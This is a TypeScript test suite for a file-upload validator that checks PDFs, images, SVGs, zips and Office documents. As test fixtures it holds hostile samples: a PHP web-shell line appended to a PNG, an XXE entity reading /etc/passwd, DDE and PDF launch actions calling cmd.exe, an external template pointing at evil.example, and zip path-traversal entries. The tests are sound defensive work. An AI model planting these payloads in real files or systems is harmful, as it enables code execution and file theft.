import test from 'node:test';
import assert from 'node:assert/strict';
import { deflateRawSync } from 'node:zlib';
import { checkFile, readZipEntries } from '../file-checks.ts';

const enc = (s: string) => new TextEncoder().encode(s);
const cat = (...parts: Uint8Array[]) => {
  const out = new Uint8Array(parts.reduce((n, p) => n + p.length, 0));
  let o = 0;
  for (const p of parts) (out.set(p, o), (o += p.length));
  return out;
};
const le = (n: number, bytes: number) => Uint8Array.from({ length: bytes }, (_, i) => (n >>> (8 * i)) & 0xff);

interface ZEntry { name: string; data: Uint8Array | string; store?: boolean; flags?: number; fakeSize?: number }
/** Minimal zip writer (CRC not computed: the checker does not verify it). */
function zip(entries: ZEntry[]): Uint8Array {
  const locals: Uint8Array[] = [];
  const central: Uint8Array[] = [];
  let offset = 0;
  for (const e of entries) {
    const raw = typeof e.data === 'string' ? enc(e.data) : e.data;
    const method = e.store ? 0 : 8;
    const comp = e.store ? raw : new Uint8Array(deflateRawSync(raw));
    const name = enc(e.name);
    const size = e.fakeSize ?? raw.length;
    const local = cat(le(0x04034b50, 4), le(20, 2), le(e.flags ?? 0, 2), le(method, 2), le(0, 4), le(0, 4), le(comp.length, 4), le(size, 4), le(name.length, 2), le(0, 2), name, comp);
    const cd = cat(le(0x02014b50, 4), le(20, 2), le(20, 2), le(e.flags ?? 0, 2), le(method, 2), le(0, 4), le(0, 4), le(comp.length, 4), le(size, 4), le(name.length, 2), le(0, 2), le(0, 2), le(0, 2), le(0, 2), le(0, 4), le(offset, 4), name);
    locals.push(local);
    central.push(cd);
    offset += local.length;
  }
  const cdBytes = cat(...central);
  const eocd = cat(le(0x06054b50, 4), le(0, 2), le(0, 2), le(entries.length, 2), le(entries.length, 2), le(cdBytes.length, 4), le(offset, 4), le(0, 2));
  return cat(...locals, cdBytes, eocd);
}

const PNG = cat(Uint8Array.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), enc('\0\0\0\rIHDR\0\0\0\x01\0\0\0\x01\x08\x06\0\0\0'), enc('\0\0\0\0IEND'), Uint8Array.from([0xae, 0x42, 0x60, 0x82]));
const JPG = cat(Uint8Array.from([0xff, 0xd8, 0xff, 0xe0]), enc('\0\x10JFIF\0\x01\x01\0\0\x01\0\x01\0\0'), Uint8Array.from([0xff, 0xd9]));
const GIF = cat(enc('GIF89a'), Uint8Array.from([1, 0, 1, 0, 0, 0, 0, 0x2c, 0, 0, 0, 0, 1, 0, 1, 0, 0, 2, 2, 0x44, 1, 0, 0x3b]));
const WEBP = cat(enc('RIFF'), le(12, 4), enc('WEBPVP8 '), le(0, 4));
const PDF_OK = enc('%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [] /Count 0 >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF');
const CT = '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"></Types>';
const docx = (extra: ZEntry[] = [], doc = '<w:document/>') => zip([{ name: '[Content_Types].xml', data: CT }, { name: '_rels/.rels', data: '<Relationships/>' }, { name: 'word/document.xml', data: doc }, ...extra]);
const ok = (name: string, bytes: Uint8Array | string, extra = {}) => checkFile({ name, bytes: typeof bytes === 'string' ? enc(bytes) : bytes, ...extra });
const code = (r: ReturnType<typeof checkFile>) => (r.ok ? 'ok' : r.code);

test('valid files of every supported type are accepted', () => {
  assert.equal(code(ok('a.pdf', PDF_OK)), 'ok');
  assert.equal(code(ok('a.png', PNG)), 'ok');
  assert.equal(code(ok('a.jpg', JPG)), 'ok');
  assert.equal(code(ok('a.JPEG', JPG)), 'ok');
  assert.equal(code(ok('a.gif', GIF)), 'ok');
  assert.equal(code(ok('a.webp', WEBP)), 'ok');
  assert.equal(code(ok('notes.txt', 'hello wörld\n')), 'ok');
  assert.equal(code(ok('README.md', '# Title\n<script>ok in markdown</script>')), 'ok');
  assert.equal(code(ok('data.csv', 'a,b\n1,2\n')), 'ok');
  assert.equal(code(ok('main.py', 'print("hi")\n')), 'ok');
  assert.equal(code(ok('Main.java', 'public class Main {}')), 'ok');
  assert.equal(code(ok('run.sh', '#!/bin/bash\necho hi\n')), 'ok');
  assert.equal(code(ok('pic.svg', '<svg xmlns="http://www.w3.org/2000/svg"><circle r="4"/></svg>')), 'ok');
  assert.equal(code(ok('r.docx', docx())), 'ok');
  assert.equal(code(ok('r.xlsx', zip([{ name: '[Content_Types].xml', data: CT }, { name: 'xl/workbook.xml', data: '<workbook/>' }]))), 'ok');
  assert.equal(code(ok('r.pptx', zip([{ name: '[Content_Types].xml', data: CT }, { name: 'ppt/presentation.xml', data: '<p/>' }]))), 'ok');
  assert.equal(code(ok('project.zip', zip([{ name: 'src/main.c', data: 'int main(){}' }, { name: 'README.md', data: 'x' }, { name: 'img/a.png', data: PNG }]))), 'ok');
  const r = ok('x.pdf', PDF_OK);
  assert.ok(r.ok && r.mime === 'application/pdf');
});

test('extension rules: blocked, unknown, double extension, per-assignment allowlist', () => {
  for (const n of ['a.exe', 'a.bat', 'a.ps1', 'a.vbs', 'a.docm', 'a.xlsm', 'a.jar', 'a.apk', 'a.dll', 'a.lnk', 'a.doc', 'a.msi', 'a.scr'])
    assert.equal(code(ok(n, 'hello')), 'extension_blocked', n);
  assert.equal(code(ok('report.pdf.exe', PDF_OK)), 'extension_blocked');
  assert.equal(code(ok('report.exe.txt', 'x')), 'extension_blocked');
  assert.equal(code(ok('a.xyz', 'x')), 'extension_not_allowed');
  assert.equal(code(ok('noext', 'x')), 'extension_not_allowed');
  assert.equal(code(ok('a.pdf', PDF_OK, { allowedExt: ['txt'] })), 'extension_not_allowed');
  assert.equal(code(ok('a.pdf', PDF_OK, { allowedExt: ['.PDF'] })), 'ok');
});

test('filename tricks are rejected', () => {
  assert.equal(code(ok('../x.txt', 'x')), 'bad_filename');
  assert.equal(code(ok('a/b.txt', 'x')), 'bad_filename');
  assert.equal(code(ok('a\0.txt', 'x')), 'bad_filename');
  assert.equal(code(ok('invoice\u202Etxt.exe', 'x')), 'bad_filename');
  assert.equal(code(ok('a'.repeat(300) + '.txt', 'x')), 'bad_filename');
});

test('size limits and empty files', () => {
  assert.equal(code(ok('a.txt', '')), 'empty_file');
  assert.equal(code(ok('a.txt', 'x'.repeat(2000), { maxBytes: 1000 })), 'too_large');
});

test('executables renamed to harmless extensions are rejected by content', () => {
  const mz = cat(enc('MZ'), new Uint8Array(100));
  const elf = cat(Uint8Array.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0]), new Uint8Array(100));
  const macho = cat(Uint8Array.from([0xcf, 0xfa, 0xed, 0xfe]), new Uint8Array(100));
  for (const name of ['a.txt', 'a.pdf', 'a.png', 'a.py', 'a.zip', 'a.docx', 'a.csv']) {
    assert.equal(code(ok(name, mz)), 'executable_content', name);
    assert.equal(code(ok(name, elf)), 'executable_content', name);
    assert.equal(code(ok(name, macho)), 'executable_content', name);
  }
  assert.equal(code(ok('a.txt', cat(Uint8Array.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), new Uint8Array(50)))), 'executable_content');
});

test('magic byte mismatch', () => {
  assert.equal(code(ok('a.pdf', 'just text')), 'bad_magic');
  assert.equal(code(ok('a.png', JPG)), 'bad_magic');
  assert.equal(code(ok('a.jpg', PNG)), 'bad_magic');
  assert.equal(code(ok('a.gif', PNG)), 'bad_magic');
  assert.equal(code(ok('a.webp', PNG)), 'bad_magic');
  assert.equal(code(ok('a.zip', 'not a zip at all')), 'bad_magic');
  assert.equal(code(ok('a.docx', PDF_OK)), 'bad_magic');
  assert.equal(code(ok('a.svg', 'plain text')), 'bad_magic');
});

test('binary content in text/code files is rejected', () => {
  assert.equal(code(ok('a.txt', Uint8Array.from([0x68, 0x00, 0x69, 0x01, 0x02, 0x03]))), 'not_text');
  assert.equal(code(ok('a.py', Uint8Array.from([0xff, 0xfe, 0xfd, 0x80, 0x81]))), 'not_text');
  assert.equal(code(ok('a.csv', PNG)), 'not_text');
});

test('PDFs with active content are rejected, including obfuscated names', () => {
  const mk = (body: string) => enc(`%PDF-1.7\n1 0 obj\n<< ${body} >>\nendobj\n%%EOF`);
  assert.equal(code(ok('a.pdf', mk('/Type /Catalog /OpenAction 3 0 R'))), 'pdf_open_action');
  assert.equal(code(ok('a.pdf', mk('/S /JavaScript /JS (app.alert(1))'))), 'pdf_javascript');
  assert.equal(code(ok('a.pdf', mk('/S /Launch /F (cmd.exe)'))), 'pdf_launch_action');
  assert.equal(code(ok('a.pdf', mk('/S /Java#53cript /J#53 (x)'))), 'pdf_javascript');
  assert.equal(code(ok('a.pdf', mk('/Type /EmbeddedFile'))), 'pdf_embedded_file');
  assert.equal(code(ok('a.pdf', mk('/AA << /O 4 0 R >>'))), 'pdf_additional_actions');
  assert.equal(code(ok('a.pdf', mk('/URI (javascript:alert(1))'))), 'pdf_dangerous_uri');
});

test('SVG with script or active content is rejected', () => {
  const svg = (inner: string) => `<svg xmlns="http://www.w3.org/2000/svg">${inner}</svg>`;
  assert.equal(code(ok('a.svg', svg('<script>alert(1)</script>'))), 'svg_script');
  assert.equal(code(ok('a.svg', svg('<circle onload="x()" r="1"/>'))), 'svg_event_handler');
  assert.equal(code(ok('a.svg', svg('<a href="javascript:alert(1)"><text>x</text></a>'))), 'svg_javascript_url');
  assert.equal(code(ok('a.svg', svg('<foreignObject><body/></foreignObject>'))), 'svg_foreign_object');
  assert.equal(code(ok('a.svg', '<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]><svg>&x;</svg>')), 'svg_entity');
  // disguised as .txt
  assert.equal(code(ok('a.txt', svg('<script>alert(1)</script>'))), 'svg_script');
});

test('images with hidden payloads (polyglots, appended data) are rejected', () => {
  assert.equal(code(ok('a.png', cat(PNG, enc('<?php system($_GET[0]); ?>')))), 'image_trailing_data');
  assert.equal(code(ok('a.gif', cat(GIF, enc('PK\x03\x04junk')))), 'image_trailing_data');
  assert.equal(code(ok('a.jpg', cat(JPG.subarray(0, JPG.length - 2), enc('<script>alert(1)</script>'), Uint8Array.from([0xff, 0xd9])))), 'polyglot');
  assert.equal(code(ok('a.jpg', cat(JPG, zip([{ name: 'a.txt', data: 'x' }])))), 'polyglot');
  assert.equal(code(ok('a.jpg', cat(JPG, PDF_OK))), 'polyglot');
  assert.equal(code(ok('a.webp', cat(WEBP, enc('<html><body>')))), 'polyglot');
});

test('zip bombs, deep nesting, traversal, encryption and bad members are rejected', () => {
  const big = new Uint8Array(30 * 1024 * 1024); // compresses ~1000:1
  assert.equal(code(ok('a.zip', zip([{ name: 'zeros.txt', data: big }]), { maxBytes: 100 * 1024 * 1024 })), 'zip_bomb');
  const many = zip(Array.from({ length: 1001 }, (_, i) => ({ name: `f${i}.txt`, data: 'x', store: true })));
  assert.equal(code(ok('a.zip', many)), 'zip_too_many_entries');
  // false header: claims 300 MB inside a tiny archive
  assert.equal(code(ok('a.zip', zip([{ name: 'x.txt', data: 'tiny', fakeSize: 300 * 1024 * 1024 }]))), 'zip_bomb');
  const l1 = zip([{ name: 'a.txt', data: 'hi' }]);
  const l2 = zip([{ name: 'l1.zip', data: l1 }]);
  const l3 = zip([{ name: 'l2.zip', data: l2 }]);
  const l4 = zip([{ name: 'l3.zip', data: l3 }]);
  assert.equal(code(ok('a.zip', l2)), 'ok');
  assert.equal(code(ok('a.zip', l4)), 'zip_too_deep');
  assert.equal(code(ok('a.zip', zip([{ name: '../../etc/passwd', data: 'x' }]))), 'zip_path_traversal');
  assert.equal(code(ok('a.zip', zip([{ name: '/abs.txt', data: 'x' }]))), 'zip_path_traversal');
  assert.equal(code(ok('a.zip', zip([{ name: 'secret.txt', data: 'x', flags: 1 }]))), 'zip_encrypted');
  assert.equal(code(ok('a.zip', zip([{ name: 'tool.exe', data: 'x' }]))), 'zip_blocked_file');
  assert.equal(code(ok('a.zip', zip([{ name: 'readme.txt', data: cat(enc('MZ'), new Uint8Array(64)) }]))), 'zip_executable_member');
  assert.equal(code(ok('a.zip', zip([{ name: 'readme.txt', data: cat(enc('MZ'), new Uint8Array(64)), store: true }]))), 'zip_executable_member');
  assert.equal(code(ok('a.zip', zip([{ name: 'inner.7z', data: 'x' }]))), 'zip_nested_archive');
  assert.equal(code(ok('a.zip', enc('PK\x03\x04garbage that is not a real archive'))), 'zip_malformed');
});

test('office documents with macros, ActiveX, DDE or external templates are rejected', () => {
  assert.equal(code(ok('a.docx', docx([{ name: 'word/vbaProject.bin', data: 'x' }]))), 'zip_blocked_file'); // .bin is blocked by name first
  assert.equal(code(ok('a.docx', docx([{ name: 'word/macros/vba.dat', data: 'x' }]))), 'office_macro');
  assert.equal(code(ok('a.docx', docx([{ name: 'word/activeX/activeX1.xml', data: '<a/>' }]))), 'office_activex');
  assert.equal(code(ok('a.docx', docx([{ name: 'word/embeddings/o.exe', data: 'x' }]))), 'zip_blocked_file');
  assert.equal(code(ok('a.docx', docx([{ name: 'word/embeddings/obj1.dat', data: 'x' }]))), 'office_embedded_object');
  assert.equal(code(ok('a.docx', docx([], '<w:document><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe </w:instrText></w:document>'))), 'office_dde');
  assert.equal(
    code(ok('a.docx', docx([{ name: 'word/_rels/settings.xml.rels', data: '<Relationships><Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>' }]))),
    'office_external_template',
  );
  assert.equal(code(ok('a.docx', zip([{ name: '[Content_Types].xml', data: CT.replace('</Types>', '<Override ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>') }, { name: 'word/document.xml', data: '<d/>' }]))), 'office_macro');
  assert.equal(code(ok('a.docx', zip([{ name: 'word/document.xml', data: '<d/>' }]))), 'office_malformed');
  assert.equal(code(ok('a.xlsx', docx())), 'office_type_mismatch');
});

test('readZipEntries lists the central directory', () => {
  const z = zip([{ name: 'a.txt', data: 'hello' }, { name: 'dir/b.txt', data: 'world', store: true }]);
  const e = readZipEntries(z)!;
  assert.deepEqual(e.map((x) => x.name), ['a.txt', 'dir/b.txt']);
  assert.equal(readZipEntries(enc('nope')), null);
});
